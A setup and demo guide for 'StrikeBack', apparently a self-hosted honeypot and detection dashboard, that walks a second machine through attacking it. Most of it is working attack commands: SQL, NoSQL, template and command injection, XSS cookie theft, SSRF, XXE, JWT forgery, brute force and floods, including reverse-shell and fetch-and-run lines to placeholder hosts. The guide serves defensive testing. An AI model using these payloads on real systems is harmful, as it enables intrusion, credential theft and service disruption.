# ⚡ StrikeBack — Complete Attack & Defense Guide
# For Two-Machine Setup: Attacker vs Defender (Kali)

---

## 🖥️ YOUR SETUP

```
┌─────────────────────────────┐         ┌──────────────────────────────┐
│   ATTACKER MACHINE          │         │   DEFENDER (KALI)            │
│   Any OS — Kali preferred   │◄───────►│   Your Kali Linux machine    │
│                             │  NETWORK│                              │
│   Runs: nmap, curl, hydra   │         │   Runs: StrikeBack           │
│         sqlmap, metasploit  │         │   IP: YOUR_KALI_IP           │
└─────────────────────────────┘         └──────────────────────────────┘
```

---

## 🔍 STEP 0 — FIND YOUR KALI IP

**Run this on your Kali (defender) machine:**

```bash
ip addr show | grep "inet " | grep -v 127
# Look for something like: inet 192.168.1.50/24
# Your KALI_IP = 192.168.1.50
```

**On attacker machine, verify you can reach Kali:**
```bash
ping YOUR_KALI_IP
# Should get replies
```

---

## 🚀 STEP 1 — START STRIKEBACK (On Kali)

```bash
cd strikeback-linux
sudo docker-compose up --build -d
```

**Wait 60 seconds, then check:**
```bash
sudo docker-compose ps
# All 6 containers should say "Up" or "healthy"
```

---

## 🌐 STEP 2 — OPEN DASHBOARDS

Open these on your Kali machine browser:

| What | URL | Description |
|------|-----|-------------|
| **StrikeBack Dashboard** | http://127.0.0.1:3000 | Your defense dashboard |
| **Honeypot Website** | http://YOUR_KALI_IP:8080 | What attacker sees |
| **API Docs** | http://127.0.0.1:8000/docs | All endpoints |

**Open the honeypot on attacker machine browser:**
```
http://YOUR_KALI_IP:8080
```
You will see a full company website called "AcmeCorp Employee Portal"

---

## 🎯 WHAT THE ATTACKER SEES (Honeypot Website)

The honeypot looks like a real corporate web application.
Every page the attacker visits is logged and shown in your dashboard.

| URL | What attacker finds |
|-----|---------------------|
| `http://KALI_IP:8080/` | Home page — company portal |
| `http://KALI_IP:8080/login` | Login form — logs every credential tried |
| `http://KALI_IP:8080/search` | Employee search — returns fake salary data |
| `http://KALI_IP:8080/employees` | Employee directory — fake names/emails |
| `http://KALI_IP:8080/finance` | Finance page — fake bank balances ($2.8M) |
| `http://KALI_IP:8080/admin` | Admin panel — links to all sensitive pages |
| `http://KALI_IP:8080/admin/users` | User table with fake bcrypt password hashes |
| `http://KALI_IP:8080/admin/config` | DB creds, AWS keys, API keys (all fake) |
| `http://KALI_IP:8080/admin/logs` | Server logs — past activity |
| `http://KALI_IP:8080/admin/backup` | Database backup files (fake) |
| `http://KALI_IP:8080/.env` | Full .env file — DB password, AWS keys, etc |
| `http://KALI_IP:8080/.git/config` | Git config with internal repo URL |
| `http://KALI_IP:8080/backup.sql` | SQL dump with fake user table |
| `http://KALI_IP:8080/robots.txt` | Lists all hidden paths to guide attacker |
| `http://KALI_IP:8080/phpmyadmin` | Fake phpMyAdmin login |

---

## 🔴 STEP 3 — ATTACK COMMANDS (Run on Attacker Machine)

Replace `KALI_IP` with your actual Kali IP in every command below.

```bash
# Set this once, use everywhere
KALI="192.168.1.50"   # ← CHANGE THIS to your Kali IP
```

---

### ══════════════════════════════════════════════
### ATTACK 1 — RECONNAISSANCE (Browse the site)
### ══════════════════════════════════════════════

**What to do:**
```bash
# Open browser on attacker machine
firefox http://$KALI:8080

# Click through every page:
# Home → Login → Search → Employees → Finance → Admin
# → Admin/Users → Admin/Config → /.env → /backup.sql
```

**What you get back:**
- `/admin/config` → DB password: `Acm3C0rp#2024!`, AWS keys, Stripe keys
- `/.env` → Full environment file with all secrets
- `/admin/users` → Password hashes for admin, jsmith, sjohnson, etc.
- `/backup.sql` → Database dump with user table
- `/robots.txt` → Map of all hidden paths

**What defender sees:**
- Multiple `HONEYPOT_HIT` and `probe` events
- Every page you visited logged with your IP
- 👁 ATTACKER VIEW tab shows every request with headers

---

### ══════════════════════════════════════════════
### ATTACK 2 — PORT SCAN
### ══════════════════════════════════════════════

**What to do:**
```bash
# Basic SYN scan
sudo nmap -sS $KALI

# Aggressive — find all services
sudo nmap -sS -sV -sC -O -p 1-10000 -T4 $KALI

# Stealth scans (FIN, NULL, XMAS)
sudo nmap -sF $KALI    # FIN scan
sudo nmap -sN $KALI    # NULL scan
sudo nmap -sX $KALI    # XMAS scan

# UDP scan
sudo nmap -sU --top-ports 100 $KALI

# Full aggressive
sudo nmap -A -p- $KALI
```

**Open ports you'll find:**
| Port | Service |
|------|---------|
| 2222 | SSH (Cowrie honeypot) |
| 3000 | React dashboard |
| 8000 | StrikeBack API |
| 8080 | HTTP Honeypot |

**What defender sees:**
- `PORT_SCAN` — medium severity
- Scapy packet sniffer detects SYN/NULL/XMAS/FIN scans individually

---

### ══════════════════════════════════════════════
### ATTACK 3 — SQL INJECTION
### ══════════════════════════════════════════════

**What to do:**
```bash
# Classic OR bypass — try to login as admin
curl "http://$KALI:8080/login?username=admin'%20OR%201=1--&password=x"

# UNION SELECT — extract data
curl "http://$KALI:8080/search?q=1'+UNION+SELECT+username,password+FROM+users--"

# Time-based blind SQLi
curl "http://$KALI:8080/search?q=1';+SELECT+SLEEP(5)--"

# Error-based SQLi
curl "http://$KALI:8080/search?q=1'+AND+EXTRACTVALUE(1,CONCAT(0x7e,version()))--"

# POST body injection
curl -X POST "http://$KALI:8080/login" \
  -H "Content-Type: application/json" \
  -d '{"username":"admin'\''--","password":"x"}'

# Stacked queries
curl "http://$KALI:8080/search?q=1';DROP+TABLE+users;--"

# Boolean blind
curl "http://$KALI:8080/search?q=1'+AND+1=1--"
curl "http://$KALI:8080/search?q=1'+AND+1=2--"

# Automated — SQLMap full scan
sqlmap -u "http://$KALI:8080/search?q=test" \
  --dbs --batch --level=3 --risk=2 \
  --output-dir=/tmp/sqlmap_results

# SQLMap on login form
sqlmap -u "http://$KALI:8080/login" \
  --data="username=admin&password=test" \
  --dbs --batch
```

**What attacker gets back:**
- Fake employee records with names, salaries, emails
- "Query executed in 0.003s" with DB connection string visible
- If you visit `/admin/config` first you can see the "real" DB creds

**What defender sees:**
- `SQL_INJECTION` — high severity
- Full payload logged in ATTACKER VIEW tab
- INSPECT button shows exact SQL string used

---

### ══════════════════════════════════════════════
### ATTACK 4 — BRUTE FORCE (Login)
### ══════════════════════════════════════════════

**What to do:**
```bash
# Manual brute force — try common passwords
for pass in admin password 123456 admin123 letmein qwerty welcome; do
  echo -n "Trying admin:$pass → "
  curl -s -o /dev/null -w "%{http_code}\n" \
    -X POST "http://$KALI:8080/login" \
    -d "username=admin&password=$pass"
  sleep 0.5
done

# Hydra HTTP form brute force
hydra -l admin -P /usr/share/wordlists/rockyou.txt \
  $KALI http-post-form \
  "/login:username=^USER^&password=^PASS^:Invalid credentials" \
  -t 10 -V

# Hydra with username list
hydra -L /usr/share/wordlists/metasploit/unix_users.txt \
  -P /usr/share/wordlists/rockyou.txt \
  $KALI http-post-form \
  "/login:username=^USER^&password=^PASS^:Invalid" \
  -t 5

# Medusa
medusa -h $KALI -u admin \
  -P /usr/share/wordlists/rockyou.txt \
  -M http -n 8080 \
  -m POST:/login:username=admin&password=PASS:Invalid \
  -t 5

# WFuzz
wfuzz -c -z file,/usr/share/wordlists/rockyou.txt \
  -d "username=admin&password=FUZZ" \
  --hc 302 "http://$KALI:8080/login"
```

**What attacker gets back:**
- Login page with "Account locked after 5 failed attempts" message
- Try `admin:admin` to see the lockout message specifically

**What defender sees:**
- `BRUTE_FORCE` — high severity
- Every username+password combination logged
- ATTACKER VIEW shows all attempted credentials

---

### ══════════════════════════════════════════════
### ATTACK 5 — SSH BRUTE FORCE (Cowrie Honeypot)
### ══════════════════════════════════════════════

**What to do:**
```bash
# Manual SSH login — Cowrie accepts ANY password
ssh -p 2222 -o StrictHostKeyChecking=no root@$KALI
# Enter ANY password — you will get in

# Once inside the fake shell, type commands:
ls -la /
cat /etc/passwd
cat /etc/shadow
whoami
uname -a
id
ifconfig
netstat -an
ps aux
find / -name "*.conf" 2>/dev/null
wget http://evil.com/malware.sh
curl http://evil.com/shell.py -o /tmp/shell.py
python3 -c "import socket; s=socket.socket(); s.connect(('evil.com',4444))"

# Cowrie records EVERY command you type
# They all appear in StrikeBack dashboard as SSH_COMMAND events

# Hydra SSH brute force
hydra -l root -P /usr/share/wordlists/rockyou.txt \
  -t 4 -s 2222 $KALI ssh -V

# Medusa SSH
medusa -h $KALI -u root \
  -P /usr/share/wordlists/rockyou.txt \
  -M ssh -n 2222 -t 4

# Patator SSH
patator ssh_login host=$KALI port=2222 \
  user=root password=FILE0 \
  0=/usr/share/wordlists/rockyou.txt \
  -x ignore:mesg='Authentication failed'
```

**What attacker gets back:**
- Fully working fake Linux shell
- Fake /etc/passwd, fake filesystem
- Can "download" malware — Cowrie saves what they download

**What defender sees:**
- `BRUTE_FORCE` — high severity (after 5 failures)
- `SSH_COMMAND` — medium severity for every command typed
- Full command history in dashboard

---

### ══════════════════════════════════════════════
### ATTACK 6 — LFI / PATH TRAVERSAL
### ══════════════════════════════════════════════

**What to do:**
```bash
# Classic path traversal
curl "http://$KALI:8080/search?file=../../../../etc/passwd"
curl "http://$KALI:8080/search?file=../../../etc/shadow"
curl "http://$KALI:8080/api/data?path=../../etc/passwd"

# URL encoded
curl "http://$KALI:8080/search?file=..%2F..%2F..%2Fetc%2Fpasswd"
curl "http://$KALI:8080/search?file=%2e%2e%2f%2e%2e%2fetc%2fpasswd"

# Double encoding
curl "http://$KALI:8080/search?file=..%252f..%252fetc%252fpasswd"

# Null byte (old PHP bypass)
curl "http://$KALI:8080/search?file=../../../../etc/passwd%00"

# Windows paths
curl "http://$KALI:8080/search?file=..\\..\\windows\\system32\\drivers\\etc\\hosts"

# /proc/self
curl "http://$KALI:8080/search?include=/proc/self/environ"
curl "http://$KALI:8080/search?page=/proc/self/cmdline"

# Log poisoning attempt
curl "http://$KALI:8080/search?file=../../../../var/log/apache2/access.log"
```

**What defender sees:**
- `LFI_ATTEMPT` — high severity
- Full path shown in ATTACKER VIEW tab

---

### ══════════════════════════════════════════════
### ATTACK 7 — COMMAND INJECTION ⚡ AUTO-BLOCK
### ══════════════════════════════════════════════

**What to do:**
```bash
# Semicolon injection
curl "http://$KALI:8080/search?q=test;cat+/etc/passwd"
curl "http://$KALI:8080/search?q=hello;id;whoami"

# Pipe injection
curl "http://$KALI:8080/search?q=test|id"
curl "http://$KALI:8080/search?q=test|cat+/etc/shadow"

# Backtick injection
curl "http://$KALI:8080/search?q=\`id\`"
curl "http://$KALI:8080/search?q=\`whoami\`"

# Subshell
curl "http://$KALI:8080/search?q=\$(id)"
curl "http://$KALI:8080/search?q=\$(cat+/etc/passwd)"

# AND/OR chaining
curl "http://$KALI:8080/search?q=test&&id"
curl "http://$KALI:8080/search?q=test||id"

# Reverse shell attempts
curl "http://$KALI:8080/api/data?cmd=;bash+-i+>%26+/dev/tcp/ATTACKER_IP/4444+0>%261"
curl "http://$KALI:8080/search?q=;wget+http://ATTACKER_IP/shell.sh+-O+/tmp/s;bash+/tmp/s"
```

⚡ **AUTO-BLOCK fires immediately** — your IP gets iptables DROP rule within 0.3 seconds.
Watch the red **⚡ AUTO-BLOCK** indicator flash in the StrikeBack header.

---

### ══════════════════════════════════════════════
### ATTACK 8 — XSS (Cross-Site Scripting)
### ══════════════════════════════════════════════

**What to do:**
```bash
# Reflected XSS
curl "http://$KALI:8080/search?q=<script>alert('XSS')</script>"
curl "http://$KALI:8080/search?q=<script>document.location='http://ATTACKER_IP/?c='+document.cookie</script>"

# Image tag XSS
curl "http://$KALI:8080/search?q=<img src=x onerror=alert(1)>"
curl "http://$KALI:8080/search?q=<img src=x onerror=fetch('http://ATTACKER_IP/?c='+document.cookie)>"

# SVG XSS
curl "http://$KALI:8080/search?q=<svg onload=alert(1)>"

# Event handler XSS
curl "http://$KALI:8080/search?q=<body onload=alert(1)>"

# JavaScript pseudo-protocol
curl "http://$KALI:8080/login?next=javascript:alert(document.cookie)"

# In POST body
curl -X POST "http://$KALI:8080/search" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "q=<script>alert(document.domain)</script>"

# BeEF hook (if BeEF is running on attacker)
curl "http://$KALI:8080/search?q=<script+src='http://ATTACKER_IP:3000/hook.js'></script>"
```

**What defender sees:**
- `XSS_ATTEMPT` — medium severity
- Full XSS payload in ATTACKER VIEW

---

### ══════════════════════════════════════════════
### ATTACK 9 — SSRF (Server-Side Request Forgery)
### ══════════════════════════════════════════════

**What to do:**
```bash
# AWS metadata endpoint
curl "http://$KALI:8080/api/data?url=http://169.254.169.254/latest/meta-data/"
curl "http://$KALI:8080/api/data?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/"

# Internal services probe
curl "http://$KALI:8080/search?url=http://localhost:5432/"    # PostgreSQL
curl "http://$KALI:8080/search?url=http://127.0.0.1:6379/"   # Redis
curl "http://$KALI:8080/search?url=http://localhost:27017/"   # MongoDB
curl "http://$KALI:8080/search?url=http://10.0.0.1:80/"      # Internal web

# GCP metadata
curl "http://$KALI:8080/api/data?url=http://metadata.google.internal/computeMetadata/v1/"

# File read via SSRF
curl "http://$KALI:8080/api/data?url=file:///etc/passwd"

# Port scanning via SSRF
for port in 22 80 443 3306 5432 6379 8080 8443; do
  echo -n "Port $port: "
  curl -s -o /dev/null -w "%{http_code}\n" \
    "http://$KALI:8080/api/data?url=http://127.0.0.1:$port/" \
    --max-time 2
done
```

**What defender sees:**
- `SSRF_ATTEMPT` — high severity

---

### ══════════════════════════════════════════════
### ATTACK 10 — DIRECTORY BRUTE FORCE
### ══════════════════════════════════════════════

**What to do:**
```bash
# Gobuster
gobuster dir \
  -u "http://$KALI:8080" \
  -w /usr/share/wordlists/dirb/common.txt \
  -t 20 -x php,html,txt,sql,env,bak \
  -o /tmp/gobuster_results.txt

# Dirb
dirb "http://$KALI:8080" \
  /usr/share/wordlists/dirb/common.txt \
  -o /tmp/dirb_results.txt

# Feroxbuster (recursive)
feroxbuster \
  -u "http://$KALI:8080" \
  -w /usr/share/wordlists/dirb/common.txt \
  -t 20 --depth 3 \
  -o /tmp/ferox_results.txt

# FFUF
ffuf -u "http://$KALI:8080/FUZZ" \
  -w /usr/share/wordlists/dirb/common.txt \
  -mc 200,301,302,403 \
  -o /tmp/ffuf_results.txt

# Manual sensitive paths
for path in .env .git .htpasswd .htaccess wp-admin wp-config.php \
            phpmyadmin pma admin config.php backup.sql backup.zip \
            database.sql db_backup.tar.gz .DS_Store server-status \
            composer.json package.json Dockerfile; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" "http://$KALI:8080/$path")
  echo "$STATUS  /$path"
done
```

**What attacker finds:**
- `/.env` → 200 OK → Full secrets file
- `/backup.sql` → 200 OK → Database dump
- `/.git/config` → 200 OK → Git repository config
- `/robots.txt` → 200 OK → Map of all hidden paths
- `/admin` → 200 OK → Admin panel
- `/admin/config` → 200 OK → All credentials

**What defender sees:**
- `DIR_BRUTEFORCE` — medium severity (after 10 x 404 in 30s)
- `SCANNER_DETECTED` — if gobuster/ffuf UA detected

---

### ══════════════════════════════════════════════
### ATTACK 11 — FULL SCANNER (Nikto / SQLMap)
### ══════════════════════════════════════════════

**What to do:**
```bash
# Nikto full web scan
nikto -h "http://$KALI:8080" \
  -output /tmp/nikto_results.txt \
  -Format txt

# Nikto with authentication attempt
nikto -h "http://$KALI:8080" -id admin:admin123

# SQLMap automated scan
sqlmap -u "http://$KALI:8080/search?q=test" \
  --dbs --tables --dump --batch \
  --level=5 --risk=3 \
  --output-dir=/tmp/sqlmap_full

# WFuzz all parameters
wfuzz -c \
  -w /usr/share/wordlists/wfuzz/general/common.txt \
  --hc 404 \
  "http://$KALI:8080/FUZZ"

# Nuclei vulnerability scanner
nuclei -u "http://$KALI:8080" \
  -t cves/ -t exposures/ -t misconfiguration/ \
  -o /tmp/nuclei_results.txt
```

**What defender sees:**
- `SCANNER_DETECTED` — medium severity (tool name in User-Agent)
- Multiple attack types detected from same IP
- Threat score climbs rapidly

---

### ══════════════════════════════════════════════
### ATTACK 12 — SYN FLOOD
### ══════════════════════════════════════════════

**What to do:**
```bash
# hping3 SYN flood on port 80
sudo hping3 -S --flood -p 80 $KALI

# With random source IPs (spoofed)
sudo hping3 -S --flood --rand-source -p 80 $KALI

# Target multiple ports
sudo hping3 -S --flood -p 8080 $KALI

# Run for 10 seconds then stop
timeout 10 sudo hping3 -S --flood -p 80 $KALI

# ICMP flood
sudo hping3 --icmp --flood $KALI

# UDP flood
sudo hping3 --udp --flood -p 53 $KALI
```

⚡ **AUTO-BLOCK fires** — attacker IP blocked within 0.3 seconds.

---

### ══════════════════════════════════════════════
### ATTACK 13 — XXE (XML External Entity)
### ══════════════════════════════════════════════

**What to do:**
```bash
# Basic XXE — read /etc/passwd
curl -X POST "http://$KALI:8080/api/data" \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<request><data>&xxe;</data></request>'

# XXE via SSRF
curl -X POST "http://$KALI:8080/api/data" \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">
]>
<request><data>&xxe;</data></request>'

# Blind XXE with out-of-band exfiltration
curl -X POST "http://$KALI:8080/api/data" \
  -H "Content-Type: application/xml" \
  -d "<?xml version=\"1.0\"?>
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM \"http://ATTACKER_IP/evil.dtd\">
  %xxe;
]><request><data>test</data></request>"
```

**What defender sees:**
- `XXE_ATTEMPT` — high severity

---

### ══════════════════════════════════════════════
### ATTACK 14 — NoSQL INJECTION
### ══════════════════════════════════════════════

**What to do:**
```bash
# MongoDB operator bypass — login as any user
curl -X POST "http://$KALI:8080/login" \
  -H "Content-Type: application/json" \
  -d '{"username":{"$gt":""},"password":{"$ne":null}}'

# Regex bypass
curl -X POST "http://$KALI:8080/login" \
  -H "Content-Type: application/json" \
  -d '{"username":{"$regex":".*"},"password":{"$ne":""}}'

# $where injection
curl "http://$KALI:8080/api/data?filter={\"\$where\":\"function(){return true}\"}"

# In query string
curl "http://$KALI:8080/search?q[\$gt]=&q[\$lt]=z"

# Array injection
curl -X POST "http://$KALI:8080/login" \
  -H "Content-Type: application/json" \
  -d '{"username":{"$in":["admin","root","superuser"]},"password":"test"}'
```

**What defender sees:**
- `NOSQL_INJECTION` — high severity

---

### ══════════════════════════════════════════════
### ATTACK 15 — SSTI (Template Injection)
### ══════════════════════════════════════════════

**What to do:**
```bash
# Jinja2 (Python/Flask)
curl "http://$KALI:8080/search?name={{7*7}}"
curl "http://$KALI:8080/search?name={{config}}"
curl "http://$KALI:8080/search?name={{config.__class__.__init__.__globals__}}"

# Twig (PHP)
curl "http://$KALI:8080/search?name={{7*'7'}}"

# FreeMarker (Java)
curl "http://$KALI:8080/search?template=\${7*7}"
curl "http://$KALI:8080/search?template=\${\"freemarker.template.utility.Execute\"?new()(\"id\")}"

# Smarty (PHP)
curl "http://$KALI:8080/search?name={7*7}"

# Pebble (Java)
curl "http://$KALI:8080/search?name={% verbatim %}{{7*7}}{% endverbatim %}"

# Ruby ERB
curl "http://$KALI:8080/search?name=<%= 7*7 %>"
```

**What defender sees:**
- `SSTI_ATTEMPT` — high severity

---

### ══════════════════════════════════════════════
### ATTACK 16 — JWT ATTACK
### ══════════════════════════════════════════════

**What to do:**
```bash
# Alg:none bypass — forge JWT without signature
curl "http://$KALI:8080/api/data" \
  -H 'Authorization: Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJyb2xlIjoiYWRtaW4iLCJ1c2VyIjoiYWRtaW4ifQ.'

# Weak secret brute force (use hashcat or john)
# First get a valid token from the app, then:
echo "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiam9obiJ9.TOKEN" \
  | python3 -c "
import sys
token = sys.stdin.read().strip()
print('JWT token found:', token)
print('Use jwt_tool or hashcat to crack the secret')
"

# jwt_tool (if installed)
# python3 jwt_tool.py TOKEN -X a   # alg:none attack
# python3 jwt_tool.py TOKEN -C -d /usr/share/wordlists/rockyou.txt  # crack

# Manual alg:none
python3 -c "
import base64, json
header = base64.urlsafe_b64encode(json.dumps({'alg':'none','typ':'JWT'}).encode()).rstrip(b'=').decode()
payload = base64.urlsafe_b64encode(json.dumps({'role':'admin','user':'admin'}).encode()).rstrip(b'=').decode()
print(f'{header}.{payload}.')
"
```

**What defender sees:**
- `JWT_ATTACK` — high severity

---

## 📊 HOW TO READ THE DATA (On Kali Dashboard)

### StrikeBack Dashboard Tabs Explained:

#### 🔴 LIVE ATTACKS tab
Shows every attack in real-time as it happens.
- Click any **IP address** → auto-fills Target IP for StrikeBack actions
- Click **INSPECT** → opens full modal with complete attacker history + raw payload

#### 👁 ATTACKER VIEW tab *(most useful for demonstrations)*
Shows **exactly what the attacker did** — expanded for every request:
- **ATTACKER REQUEST** — method, path, query string, POST body, cookies
- **ATTACKER HEADERS** — all HTTP headers (User-Agent in yellow, Authorization in red)
- **FAKE DATA SERVED** — what the honeypot gave back to attacker
- **SERVER RESPONSE** — HTTP status code + response time

Click any row to expand it. You see the complete picture of what the attacker did.

#### ⚡ STRIKEBACK LOG tab
Every countermeasure action with result:
- Real `iptables` commands that executed
- Whether they succeeded or failed
- Timestamp for each action

#### 🚫 BLOCKED IPs tab
All IPs currently blocked by iptables DROP rules.
- Shows when they were blocked and why
- UNBLOCK button removes the iptables rule

#### 🧠 THREAT INTEL tab
Scored adversary profiles:
- **Score** builds up as attacker does more (low=1pt, medium=5pt, high=10pt, critical=25pt)
- **Attack types** — all categories observed from this IP
- Higher score = more dangerous attacker

---

## 🛡️ STRIKEBACK ACTIONS — What Each Button Does

Select a target IP (click any IP in the table), then fire:

| Button | Real Linux Command | Effect |
|--------|-------------------|--------|
| ⛔ BLOCK | `iptables -I INPUT -s IP -j DROP` + OUTPUT + FORWARD | All traffic from attacker dropped |
| 🔒 ISOLATE | All 4 chains dropped both directions | Total lockout |
| 🕸 TARPIT | `iptables REJECT --reject-with tcp-reset` | TCP RST — connections rejected instantly |
| 🐢 THROTTLE | `tc qdisc htb rate 64kbit` | Bandwidth capped at 64kbps |
| 📉 RATE LIMIT | `iptables hashlimit 10/sec` | Max 10 TCP packets per second |
| 🕳 BLACKHOLE | `ip route add blackhole IP/32` | Null route at kernel level — traffic vanishes |
| ↪ REDIRECT | `iptables -t nat PREROUTING → :8080` | Attacker sent to deeper honeypot |
| 🍯 HONEYTRAP | DB tags + fake success responses | Attacker gets canary tokens |
| 🎭 FAKE RESP | Canary token injected | Token tracks if data is exfiltrated |
| 🔍 SCAN BACK | `nc -zv -w 1 IP port` × 16 ports | Passive recon — see what attacker has open |
| ✂ RESET CONN | `ss -K dst IP` | Kill all live TCP sessions right now |
| 🏷 TAG | DB annotation | Flag all events from this IP |
| 📋 REPORT | DB query | Full threat score + complete history |
| ✅ UNBLOCK | `iptables -D` all rules | Remove all blocks |
| 🌍 GEO BLOCK | `ipset add geo_block IP` | Geographic IP deny |

**BULK actions** (bottom of StrikeBack panel):
- BLOCK / ISOLATE / THROTTLE all active IPs at once (last 5 minutes)

---

## ⚡ AUTO-STRIKEBACK (Automatic — No Button Needed)

These attack types trigger **automatic block in 0.3 seconds**:

| Attack | Action |
|--------|--------|
| `COMMAND_INJECTION` | Auto-block |
| `SYN_FLOOD` | Auto-block |
| `DESERIALIZATION` | Auto-block |
| `ARP_SPOOFING` | Auto-block |

Watch the **⚡ AUTO-BLOCK** indicator flash red in the dashboard header.

---

## 📡 CHECK DATA VIA API (From Kali Terminal)

```bash
# All recent attacks (pretty printed)
curl http://127.0.0.1:8000/api/attacks | python3 -m json.tool

# Metrics summary
curl http://127.0.0.1:8000/api/metrics | python3 -m json.tool

# Blocked IPs with reasons
curl http://127.0.0.1:8000/api/blocked-ips | python3 -m json.tool

# StrikeBack action log
curl http://127.0.0.1:8000/api/strikeback-log | python3 -m json.tool

# Threat intelligence scores
curl http://127.0.0.1:8000/api/threat-intel | python3 -m json.tool

# Raw attacker requests (full headers + body)
curl http://127.0.0.1:8000/api/raw-log | python3 -m json.tool

# Full detail for one attack
curl http://127.0.0.1:8000/api/attacks/ATTACK-ID-HERE/detail | python3 -m json.tool

# Full detail for one IP
curl http://127.0.0.1:8000/api/threat-intel/ATTACKER_IP | python3 -m json.tool

# Fire StrikeBack manually
curl -X POST http://127.0.0.1:8000/api/strike \
  -H "Content-Type: application/json" \
  -d '{"ip":"ATTACKER_IP","action":"block"}'

# Interactive API docs (open in browser)
firefox http://127.0.0.1:8000/docs
```

---

## 🔧 TROUBLESHOOTING

### Attacker machine cannot reach honeypot
```bash
# On Kali — check ports are listening on 0.0.0.0
sudo ss -tlnp | grep -E "8080|2222|8000|3000"
# Each should show 0.0.0.0:PORT not 127.0.0.1:PORT

# If showing 127.0.0.1, restart with the fixed docker-compose:
sudo docker-compose down
sudo docker-compose up -d

# Check firewall on Kali
sudo ufw status
# If active, allow the ports:
sudo ufw allow 8080/tcp
sudo ufw allow 2222/tcp
sudo ufw allow 8000/tcp
sudo ufw allow 3000/tcp
```

### Attacks not showing in dashboard
```bash
# Check honeypot is logging
sudo docker exec sb-backend tail -20 /var/log/honeypot/events.log

# Send a manual test
curl -X POST http://127.0.0.1:8000/internal/event \
  -H "Content-Type: application/json" \
  -d '{"src_ip":"ATTACKER_IP","attack_type":"PORT_SCAN","severity":"medium","summary":"manual test"}'
```

### Dashboard shows Disconnected
```bash
sudo docker-compose restart backend
# Wait 20 seconds, refresh browser
```

### After reboot
```bash
cd strikeback-linux
sudo docker-compose up -d
```

### View live logs
```bash
# Backend + detection engine
sudo docker-compose logs -f backend

# Honeypot requests
sudo docker-compose logs -f honeypot

# Cowrie SSH honeypot
sudo docker-compose logs -f cowrie

# All services
sudo docker-compose logs -f
```

### Reset everything (wipe all data)
```bash
sudo docker-compose down -v
sudo docker-compose up --build -d
```

---

## 🎯 QUICK 5-MINUTE DEMO

Run this on your **attacker machine** — shows everything working in 5 minutes:

```bash
KALI="192.168.1.50"   # ← change to your Kali IP

echo "Opening honeypot website..."
firefox "http://$KALI:8080" &
sleep 2

echo "[1] Browsing sensitive pages..."
curl -s "http://$KALI:8080/.env" | head -10
curl -s "http://$KALI:8080/admin/config" -o /dev/null
curl -s "http://$KALI:8080/admin/users" -o /dev/null
echo "✓ .env and admin pages visited — check ATTACKER VIEW tab"
sleep 2

echo "[2] SQL injection..."
curl -s "http://$KALI:8080/search?q='+UNION+SELECT+username,password+FROM+users--" -o /dev/null
echo "✓ SQL_INJECTION sent"
sleep 2

echo "[3] XSS..."
curl -s "http://$KALI:8080/search?q=<script>alert(document.cookie)</script>" -o /dev/null
echo "✓ XSS_ATTEMPT sent"
sleep 2

echo "[4] Directory brute force..."
for p in .env .git wp-admin phpmyadmin admin.php config.php backup.sql .htpasswd; do
  curl -s "http://$KALI:8080/$p" -o /dev/null
done
echo "✓ DIR_BRUTEFORCE sent"
sleep 2

echo "[5] Command injection — AUTO-BLOCK will fire!"
curl -s "http://$KALI:8080/search?q=;cat+/etc/passwd" -o /dev/null
echo "✓ COMMAND_INJECTION sent — watch ⚡ AUTO-BLOCK in dashboard header"
sleep 2

echo "[6] Port scan..."
sudo nmap -sS -T4 -p 22,80,443,8080,2222 $KALI 2>/dev/null | tail -10
echo "✓ PORT_SCAN sent"
sleep 2

echo "[7] SSH honeypot..."
sshpass -p test ssh -p 2222 -o StrictHostKeyChecking=no root@$KALI "id;uname -a;cat /etc/passwd" 2>/dev/null || \
ssh -p 2222 -o StrictHostKeyChecking=no root@$KALI 2>/dev/null &
echo "✓ SSH_COMMAND sent"

echo ""
echo "═══════════════════════════════════════════"
echo " All attacks sent! Check your dashboard:"
echo " http://127.0.0.1:3000"
echo ""
echo " Tabs to check:"
echo "  🔴 LIVE ATTACKS    — see all detections"
echo "  👁 ATTACKER VIEW   — see what you sent+got"
echo "  🧠 THREAT INTEL    — see your threat score"
echo "  ⚡ STRIKEBACK LOG  — see auto-block fired"
echo "═══════════════════════════════════════════"
```

---

## 📁 SERVICE PORTS (After Fix)

| Service | Port | Accessible From |
|---------|------|-----------------|
| StrikeBack Dashboard | 3000 | Browser on any machine |
| StrikeBack API | 8000 | Any machine |
| HTTP Honeypot | 8080 | Any machine — this is what attacker hits |
| SSH Honeypot | 2222 | Any machine — Cowrie |

---

## 🧠 WHAT THE HONEYPOT GIVES BACK (Fake Data)

This table shows what fake data the attacker receives — everything is fake but realistic:

| Page Visited | Fake Data Served |
|-------------|-----------------|
| `/.env` | DB password, AWS keys, Stripe keys, SECRET_KEY |
| `/admin/config` | Full config table — DB creds, SMTP pass, API keys |
| `/admin/users` | User table with bcrypt hashes, emails, roles |
| `/admin/backup` | List of DB backup files with download links |
| `/backup.sql` | Partial SQL dump with user table |
| `/.git/config` | Internal GitLab URL, deploy bot credentials |
| `/finance` | Bank account numbers and balances |
| `/employees` | Full employee directory with salaries |
| `/search?q=anything` | Employee records with salary data |
| SSH shell (Cowrie) | Fully working fake Linux environment |

All this data is fake — but the attacker doesn't know that.
Every interaction is logged and visible in your StrikeBack dashboard.
